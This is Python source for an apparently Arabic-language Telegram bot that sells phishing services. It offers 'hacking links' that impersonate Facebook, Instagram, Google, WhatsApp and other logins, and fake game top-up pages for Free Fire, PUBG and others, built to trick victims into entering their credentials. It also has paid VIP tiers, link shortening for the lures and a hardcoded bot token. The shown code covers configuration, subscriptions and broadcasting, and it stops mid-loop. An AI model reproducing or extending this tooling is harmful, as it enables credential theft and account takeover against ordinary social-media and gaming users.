# language: Python, file: bot_server.py, runtime: Python 3, target: Flask + pyTelegramBotAPI
import os
import json
import time
import copy
import uuid
import base64
import threading
import requests
from datetime import datetime
from flask import Flask, request
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "1919645767:AAHQY6911NN3MfELUdpJcjOhU3f7A07z5sY").strip()
YOUR_ID = 1299049275
DEV_USERNAME = "salahhakers"
DEV_URL = f"https://t.me/{DEV_USERNAME}"
IMGBB_API_KEY = os.environ.get("IMGBB_API_KEY", "").strip()
SHOW_INDEX_LOGO_BUTTON = True
SUCCESS_PAGE_IMAGE = "https://i.ibb.co/FbhCf54Q/23220a9d89c69fa3219c71128dd9912b.jpg"
VICTIM_ALERT_VIDEO_URL = "https://files.catbox.moe/kmgc34.mp4"

# حدود النسخة المجانية مقابل VIP
FREE_PLATFORMS = {"facebook", "instagram", "telegram", "whatsapp"}
FREE_INDEXES = {"freefire"}
FREE_DAILY_SHORTEN_LIMIT = 5
FREE_SAVED_POSTS_LIMIT = 3

MAIN_PLATFORMS_BTN = "🌐 روابط الاختراق 📵"
MAIN_INDEXES_BTN = "🎮 إندكسات الاختراق"
MAIN_POST_MAKER_BTN = "📝 منشئ المنشورات"
MAIN_ADMIN_BTN = "⚙️ لوحة التحكم"
SHORTEN_LINKS_BTN = "✂️ اختصار الروابط"
CHANGE_INDEX_LOGO_BTN = "🖼️ تغيير صورة إندكس"
BACK_MAIN_BTN = "⬅️ رجوع"

POST_NEW_BTN = "➕ إنشاء منشور جديد"
POST_SAVED_BTN = "📂 منشوراتي المحفوظة"
POST_SKIP_BTN = "⏭️ تخطي هذه الخطوة"
POST_CANCEL_BTN = "❌ إلغاء الإنشاء"

WELCOME_BTN_DEV = "👨🏻‍🔧 مراسلة المطور"
WELCOME_BTN_REQ_ACTIVATE_VIP = "🔱طلب او تفعيل النسخة VIP 🔱"
SUB_BTN_LOCKED = "🔱طلب او تفعيل النسخة VIP 🔱"
SUB_WORDS = {"اشتراك", "إشتراك", "الإشتراك", "اشتراك مدفوع", "إشتراك مدفوع", "vip", "VIP", "تفعيل", "طلب تفعيل"}

VIP_PAY_BTN_PAYPAL = "💳 PayPal"
VIP_PAY_BTN_REDOTPAY = "🪙 RedotPay"
VIP_PAY_BTN_BARIDIMOB = "🇩🇿 BaridiMob"
VIP_PAY_BTN_FLEXI = "📱 Flexi"

DEFAULT_VIP_PAYMENT_METHODS = {
    "paypal": {
        "label": VIP_PAY_BTN_PAYPAL,
        "title": "الدفع عبر PayPal",
        "details": "تواصل مع المطور لتزويدك برابط/حساب PayPal وإرسال إثبات الدفع لتفعيل النسخة VIP."
    },
    "redotpay": {
        "label": VIP_PAY_BTN_REDOTPAY,
        "title": "الدفع عبر RedotPay",
        "details": "تواصل مع المطور لتزويدك بمعرف/عنوان RedotPay وإرسال إثبات الدفع لتفعيل النسخة VIP."
    },
    "baridimob": {
        "label": VIP_PAY_BTN_BARIDIMOB,
        "title": "الدفع عبر BaridiMob",
        "details": "تواصل مع المطور لتزويدك ببيانات RIP / BaridiMob وإرسال وصل التحويل لتفعيل النسخة VIP."
    },
    "flexi": {
        "label": VIP_PAY_BTN_FLEXI,
        "title": "الدفع عبر Flexi",
        "details": "تواصل مع المطور لتزويدك برقم Flexi وإرسال لقطة الشاشة لتفعيل النسخة VIP."
    }
}

POST_CHANNELS = {
    "facebook": "📘 فيسبوك",
    "instagram": "📸 إنستغرام",
    "telegram": "✈️ تيليجرام",
    "tiktok": "🎵 تيك توك",
    "twitter": "🐦 تويتر (X)",
    "whatsapp": "💚 واتساب",
    "general": "🌐 منشور عام"
}

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

USERS_FILE = "users.json"
VIP_USERS_FILE = "vip_users.json"
VIP_USAGE_FILE = "vip_usage.json"
INDEX_LOGOS_FILE = "index_logos.json"
BOT_CONFIG_FILE = "bot_config.json"
SAVED_POSTS_FILE = "saved_posts.json"

BOT_MODE = "open"
PENDING_ADMIN_EDIT = {}
POST_BUILDER_STATE = {}
LAST_GENERATED_LINK = {}
AWAITING_SHORTEN_INPUT = set()
BROADCAST_LOCK = threading.Lock()
ACTIVE_BROADCASTS = {}

def load_json_dict(filepath):
    if os.path.exists(filepath):
        try:
            with open(filepath, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data if isinstance(data, dict) else {}
        except Exception:
            return {}
    return {}

def save_json_dict(filepath, data):
    try:
        with open(filepath, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=4)
    except Exception as e:
        print(f"Error saving {filepath}: {e}")

def load_users():
    return load_json_dict(USERS_FILE)

def save_users(users):
    save_json_dict(USERS_FILE, users)

def record_user_activity(m):
    if not m or not m.chat:
        return
    chat_id = m.chat.id
    if chat_id == YOUR_ID:
        return
    users = load_users()
    uid_str = str(chat_id)
    uname = f"@{m.from_user.username.lstrip('@')}" if (m.from_user and m.from_user.username) else "لا يوجد"
    fname = (m.from_user.first_name if m.from_user and m.from_user.first_name else "مستخدم")
    if uid_str not in users:
        users[uid_str] = {
            "name": fname,
            "username": uname,
            "date": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        save_users(users)
        try:
            bot.send_message(
                YOUR_ID,
                f"🔔 <b>دخل شخص جديد!</b>\n👤 {fname}\n🆔 <code>{chat_id}</code>\n🔗 {uname}",
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        if uname != "لا يوجد" and users[uid_str].get("username") != uname:
            users[uid_str]["username"] = uname
            users[uid_str]["name"] = fname
            save_users(users)

# ================= نظام صلاحيات النسخة المدفوعة (VIP) =================
def load_vip_data():
    data = load_json_dict(VIP_USERS_FILE)
    if not isinstance(data.get("ids"), dict):
        data["ids"] = {}
    if not isinstance(data.get("usernames"), dict):
        data["usernames"] = {}
    return data

def save_vip_data(data):
    save_json_dict(VIP_USERS_FILE, data)

def resolve_target_user(identifier):
    cleaned = (identifier or "").strip()
    if not cleaned:
        return None, None
    users = load_users()
    if cleaned.lstrip("-").isdigit():
        uid_int = int(cleaned)
        u_info = users.get(str(uid_int), {})
        return uid_int, u_info.get("username") if u_info.get("username") != "لا يوجد" else None
    uname_clean = cleaned.lstrip("@").lower()
    for uid_str, info in users.items():
        stored_u = (info.get("username") or "").lstrip("@").lower()
        if stored_u and stored_u == uname_clean:
            try:
                return int(uid_str), f"@{uname_clean}"
            except ValueError:
                pass
    return None, f"@{uname_clean}"

def grant_vip_access(identifier):
    uid_int, uname = resolve_target_user(identifier)
    vip = load_vip_data()
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M")
    if uid_int is not None:
        vip["ids"][str(uid_int)] = {"username": uname or "لا يوجد", "granted_at": now_str}
    if uname:
        vip["usernames"][uname.lstrip("@").lower()] = {"user_id": uid_int, "granted_at": now_str}
    save_vip_data(vip)
    return uid_int, uname

def revoke_vip_access(identifier):
    uid_int, uname = resolve_target_user(identifier)
    vip = load_vip_data()
    removed = False
    if uid_int is not None and str(uid_int) in vip["ids"]:
        vip["ids"].pop(str(uid_int), None)
        removed = True
    if uname and uname.lstrip("@").lower() in vip["usernames"]:
        vip["usernames"].pop(uname.lstrip("@").lower(), None)
        removed = True
    save_vip_data(vip)
    return removed, uid_int, uname

def is_vip_user(user_id, username=None):
    if user_id == YOUR_ID:
        return True
    vip = load_vip_data()
    if str(user_id) in vip.get("ids", {}):
        return True
    if username:
        if username.lstrip("@").lower() in vip.get("usernames", {}):
            return True
    return False

def has_vip_access_for_message(m):
    uname = m.from_user.username if (m and m.from_user) else None
    uid = m.chat.id if m and m.chat else 0
    return is_vip_user(uid, uname)

def list_vip_members():
    vip = load_vip_data()
    lines = []
    for uid_str, info in vip.get("ids", {}).items():
        uname = info.get("username", "لا يوجد")
        lines.append(f"• 🆔 <code>{uid_str}</code> | 🔗 {uname}")
    for uname_key, info in vip.get("usernames", {}).items():
        uid_val = info.get("user_id")
        if uid_val is None or str(uid_val) not in vip.get("ids", {}):
            lines.append(f"• 🔗 @{uname_key} | 🆔 غير محدد بعد")
    return lines

def consume_free_shorten_quota(chat_id):
    today = datetime.now().strftime("%Y-%m-%d")
    usage = load_json_dict(VIP_USAGE_FILE)
    uid_str = str(chat_id)
    user_entry = usage.get(uid_str)
    if not isinstance(user_entry, dict) or user_entry.get("date") != today:
        user_entry = {"date": today, "count": 0}
    if user_entry["count"] >= FREE_DAILY_SHORTEN_LIMIT:
        return False, 0
    user_entry["count"] += 1
    usage[uid_str] = user_entry
    save_json_dict(VIP_USAGE_FILE, usage)
    return True, FREE_DAILY_SHORTEN_LIMIT - user_entry["count"]

def build_vip_payment_keyboard(include_dev=True):
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton(VIP_PAY_BTN_PAYPAL, callback_data="vip_pay_paypal"),
        InlineKeyboardButton(VIP_PAY_BTN_REDOTPAY, callback_data="vip_pay_redotpay"),
        InlineKeyboardButton(VIP_PAY_BTN_BARIDIMOB, callback_data="vip_pay_baridimob"),
        InlineKeyboardButton(VIP_PAY_BTN_FLEXI, callback_data="vip_pay_flexi")
    )
    if include_dev:
        kb.add(InlineKeyboardButton(WELCOME_BTN_DEV, url=DEV_URL))
    return kb

def send_vip_locked_notice(chat_id, feature_name):
    text = (
        f"<b>🔒 [ صلاحيات النسخة المدفوعة VIP ] 🔒</b>\n\n"
        f"<b>♠ الميزة: {feature_name}</b>\n"
        f"<b>⚠️ هذه الصلاحيات مخفية حالياً ولا تظهر للمستخدم إلا بعد الاشتراك وتفعيلها من طرف الإدارة.</b>\n"
        f"<b>✨ بمجرد تفعيل صلاحيات VIP لحسابك ستظهر وتُفتح لك مباشرة تلقائياً.</b>\n\n"
        f"<b>🔱 مثال على صلاحيات الاشتراك VIP عند تفعيلها:</b>\n"
        f"<b>• ظهور وفتح جميع المنصات وجميع الإندكسات.</b>\n"
        f"<b>• ظهور وفتح زر تغيير صور الإندكسات والشعارات.</b>\n"
        f"<b>• اختصار الروابط وحفظ المنشورات المدمجة بدون قيود.</b>\n\n"
        f"<b>💎 اختر وسيلة الدفع بالأسفل لطلب أو تفعيل النسخة VIP:</b>"
    )
    bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_vip_payment_keyboard(include_dev=True))

def load_custom_logos():
    return load_json_dict(INDEX_LOGOS_FILE)

def save_custom_logos(logos):
    save_json_dict(INDEX_LOGOS_FILE, logos)

def load_all_saved_posts():
    return load_json_dict(SAVED_POSTS_FILE)

def save_all_saved_posts(data):
    save_json_dict(SAVED_POSTS_FILE, data)

def get_user_posts(chat_id):
    all_posts = load_all_saved_posts()
    posts = all_posts.get(str(chat_id), [])
    return posts if isinstance(posts, list) else []

def save_user_post_item(chat_id, post_obj):
    all_posts = load_all_saved_posts()
    uid = str(chat_id)
    posts = all_posts.get(uid, [])
    if not isinstance(posts, list):
        posts = []
    post_id = post_obj.get("id") or uuid.uuid4().hex[:8]
    post_obj["id"] = post_id
    post_obj["updated_at"] = datetime.now().strftime("%Y-%m-%d %H:%M")
    replaced = False
    for idx, existing in enumerate(posts):
        if existing.get("id") == post_id:
            posts[idx] = post_obj
            replaced = True
            break
    if not replaced:
        posts.insert(0, post_obj)
    all_posts[uid] = posts
    save_all_saved_posts(all_posts)
    return post_obj

def find_user_post(chat_id, post_id):
    for p in get_user_posts(chat_id):
        if p.get("id") == post_id:
            return p
    return None

def delete_user_post(chat_id, post_id):
    all_posts = load_all_saved_posts()
    uid = str(chat_id)
    posts = all_posts.get(uid, [])
    if not isinstance(posts, list):
        return False
    new_posts = [p for p in posts if p.get("id") != post_id]
    if len(new_posts) == len(posts):
        return False
    all_posts[uid] = new_posts
    save_all_saved_posts(all_posts)
    return True

# ================= المنصات (روابط الاختراق) =================
DEFAULT_PLATFORMS = {
    "facebook": {"name": "فيسبوك", "emoji": "📘", "color": "#1877f2", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "bg_blur": "radial-gradient(circle at 20% 20%, #1877f2 0%, transparent 55%), radial-gradient(circle at 80% 30%, #00c6ff 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0a2a66 0%, #070d1a 100%)", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "إنستغرام", "emoji": "📸", "color": "#e1306c", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "bg_blur": "radial-gradient(circle at 18% 22%, #feda75 0%, transparent 50%), radial-gradient(circle at 55% 30%, #fa7e1e 0%, transparent 52%), radial-gradient(circle at 80% 45%, #d62976 0%, transparent 55%), radial-gradient(circle at 35% 85%, #962fbf 0%, #14071f 100%)", "real_url": "https://www.instagram.com"},
    "snapchat": {"name": "سناب شات", "emoji": "👻", "color": "#d4b800", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #fffc00 0%, transparent 55%), radial-gradient(circle at 78% 35%, #ffe600 0%, transparent 55%), radial-gradient(circle at 50% 85%, #b89b00 0%, #1c1803 100%)", "real_url": "https://web.snapchat.com"},
    "telegram": {"name": "تيليجرام", "emoji": "✈️", "color": "#0088cc", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #2aabee 0%, transparent 55%), radial-gradient(circle at 80% 30%, #229ed9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0b4f75 0%, #06141f 100%)", "real_url": "https://web.telegram.org"},
    "tiktok": {"name": "تيك توك", "emoji": "🎵", "color": "#fe2c55", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #25f4ee 0%, transparent 52%), radial-gradient(circle at 80% 35%, #fe2c55 0%, transparent 55%), radial-gradient(circle at 50% 85%, #ff0050 0%, #09090d 100%)", "real_url": "https://www.tiktok.com"},
    "whatsapp": {"name": "واتساب", "emoji": "💚", "color": "#25d366", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg", "bg_blur": "radial-gradient(circle at 20% 25%, #25d366 0%, transparent 55%), radial-gradient(circle at 80% 30%, #128c7e 0%, transparent 55%), radial-gradient(circle at 50% 85%, #075e54 0%, #051411 100%)", "real_url": "https://web.whatsapp.com"},
    "twitter": {"name": "تويتر (X)", "emoji": "🐦", "color": "#1da1f2", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #1da1f2 0%, transparent 55%), radial-gradient(circle at 78% 35%, #71c9f8 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0d47a1 0%, #07111e 100%)", "real_url": "https://twitter.com"},
    "youtube": {"name": "يوتيوب", "emoji": "▶️", "color": "#ff0000", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/09/YouTube_full-color_icon_%282017%29.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #ff0000 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff5e3a 0%, transparent 55%), radial-gradient(circle at 50% 85%, #7a0000 0%, #140505 100%)", "real_url": "https://m.youtube"},
    "linkedin": {"name": "لينكد إن", "emoji": "💼", "color": "#0a66c2", "logo": "https://upload.wikimedia.org/wikipedia/commons/c/ca/LinkedIn_logo_initials.png", "bg_blur": "radial-gradient(circle at 25% 25%, #0a66c2 0%, transparent 55%), radial-gradient(circle at 80% 35%, #378fe9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #063566 0%, #050d17 100%)", "real_url": "https://www.linkedin.com"},
    "pinterest": {"name": "بنترست", "emoji": "📍", "color": "#e60023", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/08/Pinterest-logo.png", "bg_blur": "radial-gradient(circle at 25% 25%, #e60023 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff4d6d 0%, transparent 55%), radial-gradient(circle at 50% 85%, #780012 0%, #140407 100%)", "real_url": "https://www.pinterest.com"},
    "google": {"name": "جوجل", "emoji": "🔍", "color": "#4285f4", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/53/Google_%22G%22_Logo.svg", "bg_blur": "radial-gradient(circle at 20% 20%, #4285f4 0%, transparent 48%), radial-gradient(circle at 80% 25%, #ea4335 0%, transparent 48%), radial-gradient(circle at 75% 80%, #fbbc05 0%, transparent 50%), radial-gradient(circle at 25% 80%, #34a853 0%, #0b101b 100%)", "real_url": "https://accounts.google.com"}
}

# ================= الإندكسات الرسمية =================
DEFAULT_INDEXES = {
    "freefire": {"name": "إندكس فري فاير", "short_name": "فري فاير", "emoji": "🔥", "color": "#ff6600", "page_bg": "linear-gradient(160deg, #ff7b00 0%, #d93800 55%, #2b0b00 100%)", "card_bg": "#18100c", "card_border": "#ff6600", "text_color": "#ffffff", "input_bg": "#261913", "input_border": "#5c341e", "reward": "💎 شحن جواهر فري فاير الرسمي", "logo": "", "real_url": "https://reward.ff.garena.com"},
    "pubg": {"name": "إندكس ببجي", "short_name": "ببجي", "emoji": "🎯", "color": "#f59e0b", "page_bg": "linear-gradient(160deg, #272216 0%, #14120c 60%, #090806 100%)", "card_bg": "#17150f", "card_border": "#f59e0b", "text_color": "#ffffff", "input_bg": "#242118", "input_border": "#574923", "reward": "🪙 شحن شدات ببجي موبايل الرسمي (UC)", "logo": "", "real_url": "https://www.midasbuy.com"},
    "codm": {"name": "إندكس كول أوف ديوتي", "short_name": "كول أوف ديوتي", "emoji": "🪖", "color": "#eab308", "page_bg": "linear-gradient(160deg, #3b3007 0%, #181406 60%, #080703 100%)", "card_bg": "#171409", "card_border": "#eab308", "text_color": "#ffffff", "input_bg": "#26210f", "input_border": "#665414", "reward": "💥 شحن نقاط كول أوف ديوتي موبايل الرسمي (CP)", "logo": "", "real_url": "https://www.callofduty.com"},
    "efootball": {"name": "إندكس إي فوتبول", "short_name": "إي فوتبول", "emoji": "⚽", "color": "#2563eb", "page_bg": "linear-gradient(160deg, #1d4ed8 0%, #0f172a 60%, #040814 100%)", "card_bg": "#0b132b", "card_border": "#3b82f6", "text_color": "#ffffff", "input_bg": "#132044", "input_border": "#254a8a", "reward": "🪙 شحن عملات إي فوتبول الرسمي (eFootball Coins)", "logo": "", "real_url": "https://www.konami.com/efootball"},
    "yallaludo": {"name": "إندكس يلا لودو", "short_name": "يلا لودو", "emoji": "🎲", "color": "#7c3aed", "page_bg": "linear-gradient(160deg, #6d28d9 0%, #3b0764 60%, #140524 100%)", "card_bg": "#190c2b", "card_border": "#9333ea", "text_color": "#ffffff", "input_bg": "#271342", "input_border": "#5b21b6", "reward": "💎 شحن ألماس وذهب يلا لودو الرسمي", "logo": "", "real_url": "https://www.yallaludo.com"},
    "billiards": {"name": "إندكس 8Ball Pool بلياردو", "short_name": "8Ball Pool بلياردو", "emoji": "🎱", "color": "#059669", "page_bg": "linear-gradient(160deg, #047857 0%, #064e3b 60%, #021a13 100%)", "card_bg": "#081f18", "card_border": "#10b981", "text_color": "#ffffff", "input_bg": "#0e3026", "input_border": "#1f6650", "reward": "💰 شحن عملات 8Ball Pool بلياردو الرسمي", "logo": "", "real_url": "https://8ballpool.com"}
}

GAME_PACKAGES = {
    "freefire": (
        [("💎 100 جوهرة", "0.99$", "106"), ("💎 310 جواهر", "2.99$", "316"), ("💎 520 جوهرة", "4.99$", "526"), ("💎 1060 جوهرة", "9.99$", "1066"), ("👑 عضوية أسبوعية", "1.99$", "Weekly"), ("👑 عضوية شهرية", "7.99$", "Monthly")],
        "شحن جواهر فري فاير الرسمي"
    ),
    "pubg": (
        [("🪙 60 UC", "0.99$", "60"), ("🪙 325 UC", "4.99$", "325"), ("🪙 660 UC", "9.99$", "660"), ("🪙 1800 UC", "24.99$", "1800"), ("👑 رويال باس", "9.99$", "RP"), ("👑 رويال باس إيليت", "24.99$", "RP+")],
        "شحن شدات ببجي موبايل الرسمي (UC)"
    ),
    "codm": (
        [("💥 80 CP", "0.99$", "80"), ("💥 420 CP", "4.99$", "420"), ("💥 880 CP", "9.99$", "880"), ("💥 2400 CP", "24.99$", "2400"), ("🎖️ باتل باس", "5.99$", "BP"), ("🎖️ باتل باس بلس", "12.99$", "BP+")],
        "شحن نقاط كول أوف ديوتي موبايل الرسمي (CP)"
    ),
    "efootball": (
        [("🪙 130 Coins", "0.99$", "130"), ("🪙 550 Coins", "4.99$", "550"), ("🪙 1040 Coins", "9.99$", "1040"), ("🪙 2130 Coins", "19.99$", "2130"), ("⚽ باقة نادي مميز", "9.99$", "ClubPack"), ("🌟 باقة نجوم الموسم", "14.99$", "SeasonPack")],
        "شحن عملات إي فوتبول الرسمي (eFootball Coins)"
    ),
    "yallaludo": (
        [("💎 90 ألماس", "0.99$", "90"), ("💎 250 ألماس", "2.99$", "250"), ("💎 500 ألماس", "4.99$", "500"), ("💎 1000 ألماس", "9.99$", "1000"), ("🪙 1M ذهب", "1.99$", "1M"), ("🪙 10M ذهب", "9.99$", "10M")],
        "شحن ألماس وذهب يلا لودو الرسمي"
    ),
    "billiards": (
        [("💰 5K كوينز", "0.99$", "5K"), ("💰 15K كوينز", "2.99$", "15K"), ("💰 30K كوينز", "4.99$", "30K"), ("💰 60K كوينز", "9.99$", "60K"), ("👑 عضوية برو", "4.99$", "Pro"), ("👑 عضوية VIP", "9.99$", "VIP")],
        "شحن عملات 8Ball Pool بلياردو الرسمي"
    )
}

DEFAULT_WELCOME_PHOTO = "https://i.ibb.co/LjjzzT1/953f97aa766821f7bd75da0117a12656.jpg"
DEFAULT_WELCOME_CAPTION = (
    "<b>🎭 [ ANONYMOUS // GHOST NETWORK ] 🎭</b>\n"
    "<b>♠ [PROXY: ACTIVE] • [ENCRYPT: ON]</b>\n\n"
    "<b>🔰 نحن لا ننسى ولا نغفر.. مرحباً بك في العقدة المظلمة</b>\n"
    "<b>☢️ توليد صفحات دخول وإندكسات بدقة عالية، تمرير البيانات عبر مسارات مشفّرة، واختصار الروابط بسرعة فائقة.</b>\n\n"
    "<b>☣️ 📵 \"We are Anonymous. We are Legion. Expect us.\"</b>\n"
    "<b>⚠️ 🔔 تنبيه: استخدم الأدوات بمسؤولية وتأكد من المسارات قبل النشر.</b>\n\n"
    "<b>♠ اختر وجهتك من الأزرار بالأسفل وابدأ التنفيذ 👇</b>"
)

def build_default_config():
    return {
        "bot_mode": "open",
        "photo_url": DEFAULT_WELCOME_PHOTO,
        "caption": DEFAULT_WELCOME_CAPTION,
        "show_index_logo_button": SHOW_INDEX_LOGO_BUTTON,
        "vip_payment_methods": copy.deepcopy(DEFAULT_VIP_PAYMENT_METHODS),
        "platforms": copy.deepcopy(DEFAULT_PLATFORMS),
        "indexes": copy.deepcopy(DEFAULT_INDEXES)
    }

def load_bot_config():
    cfg = build_default_config()
    saved = load_json_dict(BOT_CONFIG_FILE)
    if saved.get("bot_mode") in {"open", "locked", "maintenance"}:
        cfg["bot_mode"] = saved["bot_mode"]
    if isinstance(saved.get("photo_url"), str) and saved["photo_url"].strip():
        cfg["photo_url"] = saved["photo_url"].strip()
    if isinstance(saved.get("caption"), str) and saved["caption"].strip():
        cfg["caption"] = saved["caption"]
    if isinstance(saved.get("show_index_logo_button"), bool):
        cfg["show_index_logo_button"] = saved["show_index_logo_button"]
    saved_pay = saved.get("vip_payment_methods")
    if isinstance(saved_pay, dict):
        for key, overrides in saved_pay.items():
            if key in cfg["vip_payment_methods"] and isinstance(overrides, dict):
                cfg["vip_payment_methods"][key].update(overrides)
    saved_platforms = saved.get("platforms")
    if isinstance(saved_platforms, dict):
        for key, overrides in saved_platforms.items():
            if key in cfg["platforms"] and isinstance(overrides, dict):
                cfg["platforms"][key].update(overrides)
    saved_indexes = saved.get("indexes")
    if isinstance(saved_indexes, dict):
        for key, overrides in saved_indexes.items():
            if key in cfg["indexes"] and isinstance(overrides, dict):
                cfg["indexes"][key].update(overrides)
    custom_logos = load_custom_logos()
    for key, logo_val in custom_logos.items():
        if key in cfg["indexes"] and isinstance(logo_val, str) and logo_val.strip():
            cfg["indexes"][key]["logo"] = logo_val.strip()
    return cfg

def save_bot_config(cfg):
    cfg["bot_mode"] = BOT_MODE
    save_json_dict(BOT_CONFIG_FILE, cfg)
    custom_logos = load_custom_logos()
    for key, info in cfg.get("indexes", {}).items():
        if info.get("logo"):
            custom_logos[key] = info["logo"]
    save_custom_logos(custom_logos)

def set_bot_mode(new_mode):
    global BOT_MODE
    BOT_MODE = new_mode
    cfg = load_bot_config()
    cfg["bot_mode"] = new_mode
    save_bot_config(cfg)

def get_runtime_data():
    cfg = load_bot_config()
    platforms = cfg["platforms"]
    indexes = cfg["indexes"]
    all_items = {**platforms, **indexes}
    return cfg, platforms, indexes, all_items

# ================= أزرار الترحيب والاشتراك =================
def build_welcome_inline_keyboard():
    kb = InlineKeyboardMarkup(row_width=1)
    kb.add(
        InlineKeyboardButton(WELCOME_BTN_DEV, url=DEV_URL),
        InlineKeyboardButton(WELCOME_BTN_REQ_ACTIVATE_VIP, callback_data="vip_request_activate")
    )
    return kb

def build_locked_inline_keyboard():
    kb = InlineKeyboardMarkup(row_width=1)
    kb.add(InlineKeyboardButton(SUB_BTN_LOCKED, callback_data="vip_request_activate"))
    return kb

def is_subscription_word(text):
    if not text:
        return False
    cleaned = text.strip().replace("ـ", "").lower()
    return cleaned in {w.lower() for w in SUB_WORDS} or "اشتراك" in cleaned or "إشتراك" in cleaned or "تفعيل" in cleaned

def send_subscription_reply(chat_id):
    text = (
        "<b>🔱 [ اشتراك وطلب تفعيل النسخة VIP ] 🔱</b>\n\n"
        "<b>⚠️ صلاحيات النسخة المدفوعة VIP مخفية ولا تظهر للمستخدم إلا بعد الاشتراك وتفعيلها من طرف الأدمن.</b>\n"
        "<b>✅ عند تفعيل الاشتراك لحسابك ستظهر وتُفتح لك الصلاحيات تلقائياً.</b>\n\n"
        "<b>♠ مثال على صلاحيات VIP عند التفعيل:</b>\n"
        "<b>• ظهور وفتح جميع المنصات وجميع الإندكسات.</b>\n"
        "<b>• ظهور وفتح زر تغيير صور الإندكسات والشعارات.</b>\n"
        "<b>• اختصار الروابط وحفظ المنشورات بدون قيود.</b>\n\n"
        "<b>💎 اختر وسيلة الدفع بالأسفل لطلب أو تفعيل النسخة VIP:</b>"
    )
    bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_vip_payment_keyboard(include_dev=True))

@bot.callback_query_handler(func=lambda call: call.data in {
    "vip_request_activate",
    "vip_pay_paypal", "vip_pay_redotpay", "vip_pay_baridimob", "vip_pay_flexi"
})
def callback_welcome_vip_buttons(call):
    if call.data == "vip_request_activate":
        bot.answer_callback_query(call.id, WELCOME_BTN_REQ_ACTIVATE_VIP)
        send_subscription_reply(call.message.chat.id)
        return

    method_key = call.data.replace("vip_pay_", "", 1)
    cfg = load_bot_config()
    pay_methods = cfg.get("vip_payment_methods") or DEFAULT_VIP_PAYMENT_METHODS
    m_info = pay_methods.get(method_key) or DEFAULT_VIP_PAYMENT_METHODS.get(method_key, {})
    btn_label = m_info.get("label", "🔱 VIP")
    method_desc = m_info.get("title", "الدفع")
    method_details = m_info.get("details", "تواصل مع المطور لإتمام الدفع وتفعيل النسخة VIP.")
    bot.answer_callback_query(call.id, btn_label)
    bot.send_message(
        call.message.chat.id,
        f"<b>🔱 [ {btn_label} ] 🔱</b>\n\n"
        f"<b>📌 وسيلة الدفع: {method_desc}</b>\n"
        f"<b>📝 التفاصيل:</b> {method_details}\n\n"
        f"<b>⚠️ يلزم إتمام الدفع ثم تفعيل صلاحيات النسخة VIP من قبل الأدمن لتظهر وتُفتح على حسابك.</b>\n"
        f"<b>♠ مثال على الصلاحيات عند التفعيل: ظهور وفتح جميع المنصات والإندكسات، تغيير الصور، والاختصار والحفظ غير المحدود.</b>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup().add(InlineKeyboardButton(WELCOME_BTN_DEV, url=DEV_URL))
    )

# ================= الإشعار الجماعي والعداد =================
def get_recipient_ids():
    users = load_users()
    ids = []
    for uid_str in users.keys():
        try:
            uid = int(uid_str)
            if uid != YOUR_ID and uid not in ids:
                ids.append(uid)
        except ValueError:
            continue
    return ids

def build_counter_text(title, sent, failed, total, done=False):
    percent = int((sent + failed) * 100 / total) if total > 0 else 100
    status_line = "✅ اكتمل النشر!" if done else "⏳ جاري النشر..."
    return (
        f"{title}\n"
        f"{status_line}\n\n"
        f"👥 إجمالي المستلمين: <b>{total}</b>\n"
        f"📨 تم الإرسال بنجاح: <b>{sent}</b>\n"
        f"⚠️ فشل / محظور: <b>{failed}</b>\n"
        f"📈 التقدم: <b>{percent}%</b>"
    )

def run_broadcast(admin_chat_id, message_text, title):
    recipients = get_recipient_ids()
    total = len(recipients)
    if total == 0:
        bot.send_message(admin_chat_id, f"{title}\n\nℹ️ لا يوجد مستخدمون مسجلون لإرسال الإشعار إليهم حالياً.", parse_mode="HTML")
        return

    status_msg = bot.send_message(admin_chat_id, build_counter_text(title, 0, 0, total, done=False), parse_mode="HTML")
    sent = 0
    failed = 0
    last_edit_time = 0.0
    edit_interval = 1.2 if total > 25 else 0.5
    update_step = max(1, total // 25)

    for idx, uid in enumerate(recipients, start=1):
        delivered = False
        for attempt in range(2):
            try:
                bot.send_message(uid, message_text, parse_mode="HTML")
                delivered = True
                break
            except Exception as exc:
                err_str = str(exc)
                if "429" in err_str or "Too Many Requests" in err_str:
                    retry_after = 3
                    for token in err_str.split():
                        if token.isdigit():
                            retry_after = min(max(int(token), 1), 15)
                            break
                    if attempt == 0:
                        time.sleep(retry_after)
                        continue
                break

        if delivered:
            sent += 1
        else:
            failed += 1

